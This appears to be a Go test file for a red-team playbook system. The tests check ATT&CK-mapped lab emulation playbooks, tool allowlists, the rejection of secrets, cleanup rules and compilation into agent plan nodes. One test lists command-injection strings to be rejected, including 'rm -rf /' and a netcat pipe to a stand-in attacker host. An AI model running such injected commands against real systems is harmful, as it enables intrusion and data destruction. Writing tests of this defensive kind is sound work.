package playbooks

import (
	"encoding/json"
	"reflect"
	"sort"
	"strings"
	"testing"
	"testing/fstest"

	"github.com/stretchr/testify/require"

	"pwnix/internal/toolcatalog"
)

func baseTechnique() PlaybookTechnique {
	return PlaybookTechnique{
		ID:                   "T1046",
		Tactic:               "discovery",
		Name:                 "Network Service Discovery",
		NodeRole:             "recon",
		Title:                "Scan target ports",
		Instructions:         "Scan {{target}} with the explicit port list.",
		ToolAllowlist:        []string{"nmap_scan"},
		RequiresCapabilities: []string{"l3_gateway"},
		RequiresCredentials:  []string{},
		Preconditions:        []string{"{{target}} is in scope"},
		Inputs:               map[string]any{"targets": []any{"{{target}}"}, "ports": "80,443"},
		ExpectedEvidence:     []string{"Normalized scan artifact"},
		Risk:                 "medium",
		ApprovalHint:         "none",
		StepUpClasses:        []string{},
		Cleanup:              []PlaybookCleanupEntry{},
		Detection:            []string{"Connect scan from the lab runner"},
		Verification:         "Confirm {{target}} was scanned and the artifact parses.",
		DependsOn:            []int{},
	}
}

func baseSpec() PlaybookSpec {
	return PlaybookSpec{
		Name:           "test-playbook",
		Version:        "1",
		Profile:        "apt",
		Description:    "test playbook",
		Environment:    "lab",
		License:        "Apache-2.0",
		LicenseNote:    "test fixture",
		Params:         []PlaybookParam{{Name: "target", Type: "ip", Required: true}},
		Techniques:     []PlaybookTechnique{baseTechnique()},
		StopConditions: []string{"operator stop"},
		Cleanup:        []string{"remove staged files"},
	}
}

func validParams() map[string]string {
	return map[string]string{"target": "10.10.0.5"}
}

func requireInvalid(t *testing.T, spec PlaybookSpec, want string) {
	t.Helper()
	err := ValidateSpec(spec)
	require.Error(t, err)
	if want != "" {
		require.Contains(t, err.Error(), want)
	}
}

func TestPlaybookValidateRejectsUnknownToolAndBadTechnique(t *testing.T) {
	spec := baseSpec()
	require.NoError(t, ValidateSpec(spec))
	require.NoError(t, ValidateParams(spec, validParams()))

	t.Run("unknown tool", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].ToolAllowlist = []string{"bogus_tool"}
		requireInvalid(t, s, "unknown tool")
	})

	t.Run("tool role mismatch", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].NodeRole = "recon"
		s.Techniques[0].ToolAllowlist = []string{"impacket_action"}
		requireInvalid(t, s, "does not allow agent role")
	})

	t.Run("bad attack id", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].ID = "T-Rex"
		requireInvalid(t, s, "unknown or unverified ATT&CK")
	})

	t.Run("unverified attack id", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].ID = "T9999"
		requireInvalid(t, s, "unknown or unverified ATT&CK")
	})

	t.Run("attack tactic mismatch", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].ID = "T1558.003"
		s.Techniques[0].Tactic = "discovery"
		requireInvalid(t, s, "does not match verified tactic")
	})

	t.Run("invalid role", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].NodeRole = "supervisor"
		requireInvalid(t, s, "invalid node_role")
	})

	t.Run("invalid risk and approval", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].Risk = "extreme"
		requireInvalid(t, s, "invalid risk")

		s = baseSpec()
		s.Techniques[0].ApprovalHint = "maybe"
		requireInvalid(t, s, "invalid approval_hint")
	})

	t.Run("secret keys and literals", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].Inputs["password"] = "hunter2"
		requireInvalid(t, s, "secret/password input keys")

		s = baseSpec()
		s.Techniques[0].Inputs["api_key"] = "value"
		requireInvalid(t, s, "secret/password input keys")

		s = baseSpec()
		s.Techniques[0].Inputs["note"] = "AKIAIOSFODNN7EXAMPLE"
		requireInvalid(t, s, "looks like a secret")

		s = baseSpec()
		s.Techniques[0].Inputs["note"] = "password=hunter2"
		requireInvalid(t, s, "looks like a secret")
	})

	t.Run("secret params rejected", func(t *testing.T) {
		s := baseSpec()
		s.Params = append(s.Params, PlaybookParam{Name: "password", Type: "string", Required: true})
		requireInvalid(t, s, "secret/password params are not allowed")

		s = baseSpec()
		s.Params = append(s.Params, PlaybookParam{Name: "cert_password", Type: "string", Required: true})
		requireInvalid(t, s, "secret/password params are not allowed")
	})

	t.Run("literal credential ref rejected", func(t *testing.T) {
		s := baseSpec()
		s.Params = append(s.Params, PlaybookParam{Name: "credential_ref", Type: "credential_ref", Required: true})
		s.Techniques[0].Inputs["credential_ref"] = "cred-literal"
		requireInvalid(t, s, "literal credential values are not allowed")
	})

	t.Run("credential placeholder accepted", func(t *testing.T) {
		s := baseSpec()
		s.Params = append(s.Params, PlaybookParam{Name: "credential_ref", Type: "credential_ref", Required: true})
		s.Techniques[0].Inputs["credential_ref"] = "{{credential_ref}}"
		s.Techniques[0].RequiresCredentials = []string{"credential_ref"}
		require.NoError(t, ValidateSpec(s))
		params := validParams()
		params["credential_ref"] = "cred-1"
		require.NoError(t, ValidateParams(s, params))
	})

	t.Run("cloud credential and account params accepted", func(t *testing.T) {
		s := baseSpec()
		s.Params = append(s.Params,
			PlaybookParam{Name: "cloud_account_id", Type: "cloud_account_id", Required: true},
			PlaybookParam{Name: "cloud_credential_ref", Type: "cloud_credential_ref", Required: true},
		)
		s.Techniques[0].ToolAllowlist = []string{"cloud_enum_scan"}
		s.Techniques[0].Inputs = map[string]any{
			"cloud_account_id":     "{{cloud_account_id}}",
			"cloud_credential_ref": "{{cloud_credential_ref}}",
		}
		s.Techniques[0].RequiresCredentials = []string{"cloud_account_id", "cloud_credential_ref"}
		require.NoError(t, ValidateSpec(s))
		params := validParams()
		params["cloud_account_id"] = "123456789012"
		params["cloud_credential_ref"] = "cloud-cred-1"
		require.NoError(t, ValidateParams(s, params))
		plan, err := Compile(s, params, "pb-cloud")
		require.NoError(t, err)
		require.NotEmpty(t, plan.AddNodes)
		require.Contains(t, plan.AddNodes[0].Instructions, `"cloud_account_id":"123456789012"`)
	})

	t.Run("cloud credential-ref params compile", func(t *testing.T) {
		s := baseSpec()
		s.Params = append(s.Params,
			PlaybookParam{Name: "credential_ref", Type: "credential_ref", Required: true},
			PlaybookParam{Name: "cloud_account_id", Type: "cloud_account_id", Required: true},
		)
		s.Techniques[0].ToolAllowlist = []string{"cloud_enum_scan"}
		s.Techniques[0].Inputs = map[string]any{
			"cloud_account_id": "{{cloud_account_id}}",
			"credential_ref":   "{{credential_ref}}",
		}
		s.Techniques[0].RequiresCredentials = []string{"credential_ref", "cloud_account_id"}
		require.NoError(t, ValidateSpec(s))
		params := validParams()
		params["credential_ref"] = "cred-1"
		params["cloud_account_id"] = "123456789012"
		require.NoError(t, ValidateParams(s, params))
		plan, err := Compile(s, params, "pb-cloud-ref")
		require.NoError(t, err)
		require.NotEmpty(t, plan.AddNodes)
		require.Contains(t, plan.AddNodes[0].Instructions, `"credential_ref":"cred-1"`)
		require.Contains(t, plan.AddNodes[0].Instructions, `"cloud_account_id":"123456789012"`)
	})

	t.Run("persistence requires cleanup", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].ID = "T1053.005"
		s.Techniques[0].Tactic = "persistence"
		s.Techniques[0].Name = "Scheduled Task"
		s.Techniques[0].NodeRole = "exploit"
		s.Techniques[0].ToolAllowlist = []string{"winrm_powershell"}
		s.Techniques[0].ApprovalHint = "step_up"
		s.Techniques[0].StepUpClasses = []string{"persistence"}
		requireInvalid(t, s, "persistence techniques require at least one cleanup entry")
		s.Techniques[0].Cleanup = []PlaybookCleanupEntry{{Kind: "persistence", Description: "delete task"}}
		require.NoError(t, ValidateSpec(s))
	})

	t.Run("invalid cleanup kind", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].Cleanup = []PlaybookCleanupEntry{{Kind: "nonsense", Description: "x"}}
		requireInvalid(t, s, "invalid cleanup kind")
	})

	t.Run("unknown placeholder and undeclared param", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].Instructions = "Scan {{missing}}"
		requireInvalid(t, s, "undeclared param")

		s = baseSpec()
		s.Techniques[0].Inputs["targets"] = []any{"{{missing}}"}
		requireInvalid(t, s, "undeclared param")

		s = baseSpec()
		s.Params = nil
		requireInvalid(t, s, "undeclared param")
	})

	t.Run("bad placeholder syntax", func(t *testing.T) {
		for _, tmpl := range []string{"Scan {target}", "Scan target}", "Scan {{target}", "Scan {{tar get}}", "Scan {{target}}}"} {
			s := baseSpec()
			s.Techniques[0].Instructions = tmpl
			requireInvalid(t, s, "")
		}
	})

	t.Run("depends bounds and duplicates", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].DependsOn = []int{0}
		requireInvalid(t, s, "must be in [0,0)")

		s = baseSpec()
		second := baseTechnique()
		second.ID = "T1018"
		second.Name = "Remote System Discovery"
		second.Title = "Second"
		second.Instructions = "Also scan {{target}}"
		second.DependsOn = []int{0, 0}
		s.Techniques = append(s.Techniques, second)
		requireInvalid(t, s, "duplicate depends_on")

		s = baseSpec()
		second = baseTechnique()
		second.ID = "T1018"
		second.Name = "Remote System Discovery"
		second.Title = "Second"
		second.Instructions = "Also scan {{target}}"
		second.DependsOn = []int{3}
		s.Techniques = append(s.Techniques, second)
		requireInvalid(t, s, "must be in [0,1)")
	})

	t.Run("duplicate technique id", func(t *testing.T) {
		s := baseSpec()
		second := baseTechnique()
		second.DependsOn = []int{0}
		s.Techniques = append(s.Techniques, second)
		requireInvalid(t, s, "duplicate ATT&CK technique id")
	})

	t.Run("unsupported input value", func(t *testing.T) {
		s := baseSpec()
		s.Techniques[0].Inputs["extra"] = map[string]any{"a": "b"}
		requireInvalid(t, s, "unsupported input value type")
	})
}

func TestPlaybookParamsRejectInjection(t *testing.T) {
	spec := baseSpec()
	good := validParams()
	require.NoError(t, ValidateParams(spec, good))

	for _, bad := range []string{
		"10.10.0.5; rm -rf /",
		"10.10.0.5 && whoami",
		"10.10.0.5 | nc attacker 4444",
		"$(whoami)",
		"10.10.0.5`id`",
		"10.10.0.5\r\nmalicious",
		"10.10.0.5 {target}",
	} {
		params := validParams()
		params["target"] = bad
		require.Error(t, ValidateParams(spec, params), "param %q should be rejected", bad)
	}
	require.ErrorContains(t, ValidateParams(spec, map[string]string{"target": "10.10.0.5", "unknown": "x"}), "unknown playbook param")
	require.ErrorContains(t, ValidateParams(spec, map[string]string{}), "required playbook param")
}

func TestDecodeSpecStrict(t *testing.T) {
	good, err := MarshalSpec(baseSpec())
	require.NoError(t, err)
	_, err = DecodeSpec(good)
	require.NoError(t, err)

	_, err = DecodeSpec([]byte(`{"name":"x","version":"1","profile":"apt","description":"d","params":[],"techniques":[],"stop_conditions":[],"cleanup":[],"environment":"lab","unknown":true}`))
	require.ErrorContains(t, err, "unknown field")

	_, err = DecodeSpec(append(append([]byte{}, good...), []byte(` {}`)...))
	require.ErrorContains(t, err, "trailing")

	_, err = DecodeSpec([]byte(`{"name":`))
	require.Error(t, err)
}

func TestCatalogAllValid(t *testing.T) {
	specs, err := LoadCatalog()
	require.NoError(t, err)
	require.Len(t, specs, 8)
	names := make([]string, 0, len(specs))
	for _, spec := range specs {
		names = append(names, spec.Name)
	}
	sort.Strings(names)
	require.Equal(t, []string{
		"ad-credential-access", "ad-enumeration", "ad-lateral-movement-lab", "ad-persistence-cleanup-lab",
		"apt-ad-chain", "apt-phishing-chain", "apt-windows-chain",
		"cloud-audit-emulation",
	}, names)

	for _, spec := range specs {
		require.NoError(t, ValidateSpec(spec), spec.Name)
		require.NotEqual(t, "ad-emulation-chain", spec.Name)
		params := catalogParams(spec)
		require.NoError(t, ValidateParams(spec, params), spec.Name)
		compiled, err := CompileWithContext(spec, params, "catalog-"+spec.Name)
		require.NoError(t, err, spec.Name)
		require.Len(t, compiled.Plan.AddNodes, len(spec.Techniques)+1)
		require.Len(t, compiled.TechniqueContext, len(spec.Techniques)+1)
		for _, t2 := range spec.Techniques {
			require.True(t, IsVerifiedTechnique(t2.ID), "%s uses unverified %s", spec.Name, t2.ID)
			require.NotEmpty(t, t2.ToolAllowlist)
			require.NotEmpty(t, t2.Verification)
		}
		if spec.Name == "ad-persistence-cleanup-lab" {
			for _, t2 := range spec.Techniques {
				require.NotEmpty(t, t2.Cleanup, "persistence technique %s needs cleanup", t2.ID)
			}
		}
	}
	for _, name := range []string{"ad-enumeration", "ad-credential-access", "ad-lateral-movement-lab", "ad-persistence-cleanup-lab", "cloud-audit-emulation"} {
		_, err := LoadCatalogSpec(name)
		require.NoError(t, err)
	}
}

func catalogParams(spec PlaybookSpec) map[string]string {
	params := map[string]string{}
	for _, p := range spec.Params {
		if !p.Required {
			continue
		}
		switch p.Name {
		case "domain":
			params[p.Name] = "lab.rt"
		case "dc_ip", "target", "target_ip":
			params[p.Name] = "10.10.0.5"
		case "credential_ref":
			params[p.Name] = "cred-1"
		case "cloud_credential_ref":
			params[p.Name] = "cloud-cred-1"
		case "cloud_account_id", "account":
			params[p.Name] = "123456789012"
		case "provider":
			params[p.Name] = "aws"
		case "region":
			params[p.Name] = "us-east-1"
		case "lab_user":
			params[p.Name] = "rtlabuser"
		default:
			params[p.Name] = "value"
		}
	}
	return params
}

func TestCatalogLateralToolInputAlignment(t *testing.T) {
	spec, err := LoadCatalogSpec("ad-lateral-movement-lab")
	require.NoError(t, err)
	byID := map[string]PlaybookTechnique{}
	for _, tech := range spec.Techniques {
		byID[tech.ID] = tech
	}
	winrm := byID["T1021.006"]
	require.Equal(t, []string{"winrm_powershell"}, winrm.ToolAllowlist)
	require.Equal(t, "whoami", winrm.Inputs["script"])
	require.Equal(t, "{{target}}", winrm.Inputs["target"])
	require.Equal(t, "{{credential_ref}}", winrm.Inputs["credential_ref"])
	require.NotContains(t, winrm.Inputs, "command")

	smb := byID["T1021.002"]
	require.Equal(t, []string{"netexec_action"}, smb.ToolAllowlist)
	require.Equal(t, "enum_shares", smb.Inputs["action"])
	require.Equal(t, "smb", smb.Inputs["protocol"])
	require.Contains(t, smb.Instructions, "smbclient_ls")
}

func TestLoadCatalogFromFSRejectsDuplicates(t *testing.T) {
	first, err := MarshalSpec(baseSpec())
	require.NoError(t, err)
	other := baseSpec()
	other.Name = "other-playbook"
	second, err := MarshalSpec(other)
	require.NoError(t, err)

	valid := fstest.MapFS{
		"a.json": {Data: first},
		"b.json": {Data: second},
	}
	specs, err := loadCatalogFromFS(valid, "*.json")
	require.NoError(t, err)
	require.Len(t, specs, 2)

	duplicate := fstest.MapFS{
		"a.json": {Data: first},
		"b.json": {Data: first},
	}
	_, err = loadCatalogFromFS(duplicate, "*.json")
	require.ErrorContains(t, err, "duplicate playbook test-playbook v1")

	_, err = loadCatalogFromFS(fstest.MapFS{}, "*.json")
	require.ErrorContains(t, err, "catalog is empty")
}

func TestRegisterToolRoles(t *testing.T) {
	const name = "rt_test_internal_tool"
	require.Error(t, RegisterToolRoles("", []string{"verifier"}))
	require.Error(t, RegisterToolRoles(name, nil))
	require.Error(t, RegisterToolRoles(name, []string{"not-a-role"}))

	require.NoError(t, RegisterToolRoles(name, []string{"verifier"}))
	ok, err := toolAllowsRole(name, "verifier")
	require.NoError(t, err)
	require.True(t, ok)
	_, err = toolAllowsRole(name, "recon")
	require.ErrorContains(t, err, "does not allow agent role")
	_, err = toolAllowsRole("rt_test_still_unknown_tool", "verifier")
	require.ErrorContains(t, err, "unknown tool")

	// Re-registration unions roles instead of replacing the earlier set.
	require.NoError(t, RegisterToolRoles(name, []string{"recon"}))
	ok, err = toolAllowsRole(name, "verifier")
	require.NoError(t, err)
	require.True(t, ok, "earlier verifier role must be preserved")
	ok, err = toolAllowsRole(name, "recon")
	require.NoError(t, err)
	require.True(t, ok, "new recon role must be added")

	spec := baseSpec()
	spec.Techniques[0].NodeRole = "verifier"
	spec.Techniques[0].ToolAllowlist = []string{name}
	require.NoError(t, ValidateSpec(spec))
}

func TestParamValuesRejectSecretLike(t *testing.T) {
	const (
		awsKey  = "AKIAIOSFODNN7EXAMPLE"
		jwt     = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
		assign  = "password=hunter2"
		goodRef = "cred-1"
	)
	for _, typ := range []string{"credential_ref", "cloud_credential_ref"} {
		spec := baseSpec()
		spec.Params = append(spec.Params, PlaybookParam{Name: "reference", Type: typ, Required: true})
		params := validParams()
		for _, bad := range []string{awsKey, jwt, assign} {
			params["reference"] = bad
			err := ValidateParams(spec, params)
			require.ErrorContains(t, err, "looks like a secret", "%s %q", typ, bad)
		}
		params["reference"] = goodRef
		require.NoError(t, ValidateParams(spec, params))
	}

	spec := baseSpec()
	spec.Params = append(spec.Params, PlaybookParam{Name: "cloud_account_id", Type: "cloud_account_id", Required: true})
	params := validParams()
	params["cloud_account_id"] = awsKey
	require.ErrorContains(t, ValidateParams(spec, params), "looks like a secret")
}

func TestCompilePlaybookToPlanNodes(t *testing.T) {
	spec := baseSpec()
	second := baseTechnique()
	second.ID = "T1018"
	second.Name = "Remote System Discovery"
	second.Title = "Second scan"
	second.Instructions = "Re-scan {{target}} after the first pass."
	second.DependsOn = []int{0}
	spec.Techniques = append(spec.Techniques, second)
	params := validParams()

	plan, err := Compile(spec, params, "pb-1")
	require.NoError(t, err)
	require.Len(t, plan.AddNodes, 3)
	require.Contains(t, plan.Rationale, "test-playbook v1")
	require.Equal(t, "T1046 Network Service Discovery", plan.AddNodes[0].Title)
	require.Equal(t, "recon", plan.AddNodes[0].AgentRole)
	require.Equal(t, []string{"nmap_scan"}, plan.AddNodes[0].ToolIntent)
	require.Empty(t, plan.AddNodes[0].DependsOnNodeIDs)
	require.Equal(t, "Normalized scan artifact", plan.AddNodes[0].ExpectedOutput)
	require.Contains(t, plan.AddNodes[0].SuccessCriteria, "10.10.0.5")
	require.Contains(t, plan.AddNodes[0].Instructions, "ATT&CK: T1046 (discovery)")
	require.Contains(t, plan.AddNodes[0].Instructions, "Inputs JSON: {\"ports\":\"80,443\",\"targets\":[\"10.10.0.5\"]}")
	require.Equal(t, []string{"pb-pb-1-t0"}, plan.AddNodes[1].DependsOnNodeIDs)

	final := plan.AddNodes[2]
	require.Equal(t, "Verify evidence and cleanup (test-playbook)", final.Title)
	require.Equal(t, "verifier", final.AgentRole)
	require.Empty(t, final.ToolIntent)
	require.Equal(t, []string{"pb-pb-1-t1"}, final.DependsOnNodeIDs)
	require.Equal(t, "verification summary and cleanup attestation reference", final.ExpectedOutput)
	require.Contains(t, final.SuccessCriteria, "cleanup actions done with attestation")
	require.Contains(t, final.Instructions, "Do not execute new offensive actions")
	require.Contains(t, final.Instructions, "remove staged files")
	require.Len(t, plan.Edges, 2)
	require.Equal(t, "depends_on", plan.Edges[0].Kind)
	require.Equal(t, "pb-pb-1-t0", plan.Edges[0].From)
	require.Equal(t, "pb-pb-1-t1", plan.Edges[0].To)
	require.Equal(t, "pb-pb-1-verify-cleanup", plan.Edges[1].To)

	compiled, err := CompileWithContext(spec, params, "pb-1")
	require.NoError(t, err)
	require.Equal(t, plan, compiled.Plan)
	require.Len(t, compiled.TechniqueContext, 3)
	require.Equal(t, "T1046", compiled.TechniqueContext[0]["technique_id"])
	require.Equal(t, "pb-pb-1-t0", compiled.TechniqueContext[0]["node_id"])
	require.Contains(t, compiled.TechniqueContext[0]["verification"], "10.10.0.5")
	require.Equal(t, "verify_cleanup", compiled.TechniqueContext[2]["kind"])
	require.Contains(t, compiled.TechniqueContext[2]["cleanup"], "remove staged files")

	again, err := Compile(spec, params, "pb-1")
	require.NoError(t, err)
	require.True(t, reflect.DeepEqual(plan, again), "compile must be deterministic")

	other, err := Compile(spec, params, "pb-2")
	require.NoError(t, err)
	require.Equal(t, "pb-pb-2-t0", other.AddNodes[1].DependsOnNodeIDs[0])
	require.Equal(t, "pb-pb-2-t1", other.AddNodes[2].DependsOnNodeIDs[0])
	require.Equal(t, "pb-pb-2-verify-cleanup", other.Edges[1].To)
}

func TestCompileRejectsBadParams(t *testing.T) {
	spec := baseSpec()
	_, err := Compile(spec, map[string]string{}, "pb-1")
	require.ErrorContains(t, err, "required playbook param")

	_, err = Compile(spec, map[string]string{"target": "not-an-ip"}, "pb-1")
	require.ErrorContains(t, err, "valid IP")

	_, err = Compile(spec, map[string]string{"target": "10.10.0.5", "extra": "x"}, "pb-1")
	require.ErrorContains(t, err, "unknown playbook param")

	_, err = Compile(spec, map[string]string{"target": "10.10.0.5;id"}, "pb-1")
	require.ErrorContains(t, err, "forbidden characters")

	// A placeholder for an optional param with no value fails strictly.
	spec.Params = append(spec.Params, PlaybookParam{Name: "optional_note", Type: "string", Required: false})
	spec.Techniques[0].Instructions = "Use {{optional_note}}"
	_, err = Compile(spec, validParams(), "pb-1")
	require.ErrorContains(t, err, "has no value")
}

func TestAttackIDs(t *testing.T) {
	ids := VerifiedTechniqueIDs()
	require.NotEmpty(t, ids)
	require.True(t, sort.StringsAreSorted(ids))
	for _, id := range ids {
		tech, ok := LookupTechnique(id)
		require.True(t, ok)
		require.Equal(t, id, tech.ID)
		require.NotEmpty(t, tech.Tactic)
		require.NotEmpty(t, tech.Name)
		require.False(t, strings.ContainsAny(id, " -"))
	}
	require.True(t, IsVerifiedTechnique("T1003.006"))
	require.False(t, IsVerifiedTechnique("T9999"))
	require.False(t, IsVerifiedTechnique("T-Rex"))
	require.Equal(t, "Network Service Discovery", TechniqueName("T1046"))
	require.Equal(t, "T9999", TechniqueName("T9999"))
}

// TestCatalogTechniqueInputsBuildValidArgv renders every embedded catalog
// technique against sample params and runs the real manifest argv builder.
// This catches drift between playbook inputs and toolcatalog schemas (for
// example enum/action/protocol combinations) before a gated lab run.
func TestCatalogTechniqueInputsBuildValidArgv(t *testing.T) {
	specs, err := LoadCatalog()
	require.NoError(t, err)
	require.NotEmpty(t, specs)
	for _, spec := range specs {
		params := map[string]string{}
		for _, p := range spec.Params {
			switch p.Name {
			case "domain", "realm":
				params[p.Name] = "corp.example"
			case "dc_ip", "target":
				params[p.Name] = "10.0.0.10"
			case "lab_user":
				params[p.Name] = "rtlabuser"
			case "provider":
				params[p.Name] = "aws"
			case "region":
				params[p.Name] = "us-east-1"
			default:
				switch p.Type {
				case "ip":
					params[p.Name] = "10.0.0.10"
				case "credential_ref", "cloud_credential_ref":
					params[p.Name] = "cred-1"
				case "cloud_account_id":
					params[p.Name] = "123456789012"
				default:
					params[p.Name] = "corp.example"
				}
			}
		}
		for i, tech := range spec.Techniques {
			t.Run(spec.Name+"/"+tech.ID, func(t *testing.T) {
				rendered, err := renderInputsJSON(i, tech.Inputs, params)
				require.NoError(t, err)
				var renderedObj map[string]any
				require.NoError(t, json.Unmarshal([]byte(rendered), &renderedObj))
				usedInputKeys := map[string]bool{}
				for _, tool := range tech.ToolAllowlist {
					manifest, ok := toolcatalog.Get(tool)
					if !ok {
						if _, _, roleErr := toolRolesFor(tool); roleErr == nil {
							continue // internal control-plane tool (e.g. M9)
						}
						require.True(t, ok, "unknown tool %q", tool)
					}
					schema := map[string]any{}
					require.NoError(t, json.Unmarshal(manifest.InputSchema, &schema))
					props, _ := schema["properties"].(map[string]any)
					if manifest.Pack == "cloud" {
						// Cloud techniques can list tools with disjoint strict
						// schemas. Project only keys declared by the tool schema
						// WITHOUT injecting or rewriting values, require every
						// schema-required field to come from the playbook, and
						// run the real strict ValidateArgs + BuildArgs path.
						for k := range props {
							usedInputKeys[k] = true
						}
						projected := map[string]any{}
						for k, v := range renderedObj {
							if _, ok := props[k]; ok {
								projected[k] = v
							}
						}
						if required, ok := schema["required"].([]any); ok {
							for _, reqRaw := range required {
								req, _ := reqRaw.(string)
								_, present := projected[req]
								require.True(t, present, "%s %s missing required %s input for %s", spec.Name, tech.ID, req, tool)
							}
						}
						adapted, merr := json.Marshal(projected)
						require.NoError(t, merr)
						_, verr := manifest.ValidateArgs(adapted)
						require.NoError(t, verr)
						ctx := toolcatalog.ArgBuildContext{
							CloudProvider: "aws", CloudProviderAccountID: "123456789012",
							CloudAccountID: params["account"], Region: params["region"],
							Endpoint: "https://sts.amazonaws.com", CredentialRef: params["credential_ref"],
						}
						if v, ok := projected["cloud_account_id"].(string); ok {
							ctx.CloudAccountID = v
						}
						if v, ok := projected["region"].(string); ok {
							ctx.Region = v
						}
						if v, ok := projected["credential_ref"].(string); ok {
							ctx.CredentialRef = v
						}
						_, err := manifest.BuildArgs(adapted, ctx)
						require.NoError(t, err, "%s %s inputs do not build valid %s argv: %s", spec.Name, tech.ID, tool, adapted)
						continue
					}
					usedInputKeys = map[string]bool{}
					_, err := manifest.BuildArgs([]byte(rendered))
					require.NoError(t, err, "%s %s inputs do not build valid %s argv: %s", spec.Name, tech.ID, tool, rendered)
				}
				if len(tech.ToolAllowlist) > 0 {
					for _, tool := range tech.ToolAllowlist {
						manifest, _ := toolcatalog.Get(tool)
						if manifest.Pack == "cloud" {
							for k := range renderedObj {
								require.True(t, usedInputKeys[k], "%s %s input %q is not accepted by any allowlisted cloud tool schema", spec.Name, tech.ID, k)
							}
							break
						}
					}
				}
			})
		}
	}
}

// TestCatalogLicenseNotesMatchManifests keeps user-facing playbook license
// notes aligned with the finalized tool license table. Nmap is NPSL (not
// GPL-2.0), BloodHound.py is MIT (not Apache-2.0), Impacket is Apache-2.0
// modified/internal-only, and Evil-WinRM is LGPL-3.0-only.
func TestCatalogLicenseNotesMatchManifests(t *testing.T) {
	expected := map[string][]string{
		"nmap_scan":          {"NPSL"},
		"netexec_action":     {"NetExec BSD-2-Clause"},
		"bloodhound_collect": {"BloodHound.py MIT"},
		"impacket_action":    {"Impacket Apache-2.0 (modified", "internal-only"},
		"certipy_action":     {"Certipy MIT"},
		"kerbrute_enum":      {"Kerbrute Apache-2.0"},
		"winrm_powershell":   {"Evil-WinRM LGPL-3.0-only", "pywinrm MIT"},
		"prowler_scan":       {"Prowler Apache-2.0"},
		"pacu_action":        {"Pacu BSD-3-Clause"},
		"stratus_run":        {"Stratus Red Team Apache-2.0"},
		"cloud_enum_scan":    {"cloud_enum MIT"},
		"session_collect":    {"M9 internal tools"},
		"exfil_stage":        {"M9 internal tools"},
		"exfil_c2_send":      {"M9 internal tools"},
		"phishing_simulate":  {"M9 internal tools"},
	}
	stale := map[string][]string{
		"nmap_scan":          {"GPL-2.0"},
		"bloodhound_collect": {"BloodHound.py Apache-2.0"},
		"impacket_action":    {"Impacket Apache-2.0,", "Impacket Apache-2.0."},
		"winrm_powershell":   {"BSD-3-Clause"},
	}
	specs, err := LoadCatalog()
	require.NoError(t, err)
	require.NotEmpty(t, specs)
	for _, spec := range specs {
		tools := map[string]bool{}
		for _, tech := range spec.Techniques {
			for _, tool := range tech.ToolAllowlist {
				tools[tool] = true
			}
		}
		for tool := range tools {
			tokens, ok := expected[tool]
			require.True(t, ok, "%s uses %q without a license-token expectation", spec.Name, tool)
			for _, token := range tokens {
				require.Contains(t, spec.LicenseNote, token, "%s license_note must name %q", spec.Name, token)
			}
			for _, token := range stale[tool] {
				require.NotContains(t, spec.LicenseNote, token, "%s license_note keeps stale %q", spec.Name, token)
			}
		}
	}
}
